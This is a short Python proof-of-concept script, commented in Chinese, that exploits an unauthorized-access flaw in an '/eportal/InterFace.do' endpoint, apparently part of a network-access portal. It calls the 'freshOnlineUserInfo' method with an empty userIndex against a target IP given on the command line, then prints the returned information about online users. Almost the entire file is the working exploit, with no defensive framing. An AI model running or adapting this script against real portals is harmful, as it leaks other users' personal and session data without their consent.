"""
freshOnlineUserInfo 同款越权 PoC

与 getOnlineUserInfo 类似，但返回更完整的在线用户信息。
"""

import requests
import sys


def fetch_fresh_online_user_info(target: str, user_index: str = "", port: int = 80):
    """
    获取在线用户信息（更完整版本）
    
    Args:
        target: 目标 IP
        user_index: userIndex (空=越权)
        port: 端口
    """
    url = f"http://{target}:{port}/eportal/InterFace.do"
    params = {
        "method": "freshOnlineUserInfo",
        "userIndex": user_index,
    }
    
    print(f"[*] 请求: {url}")
    print(f"[*] userIndex='{user_index}'")
    
    try:
        resp = requests.get(url, params=params, timeout=10)
    except Exception as e:
        print(f"[-] 失败: {e}")
        return
    
    print(f"[*] HTTP {resp.status_code}")
    print(f"[*] 响应内容:\n{resp.text[:2000]}")


if __name__ == '__main__':
    import sys
    target = sys.argv[1] if len(sys.argv) > 1 else input("目标IP: ")
    fetch_fresh_online_user_info(target)
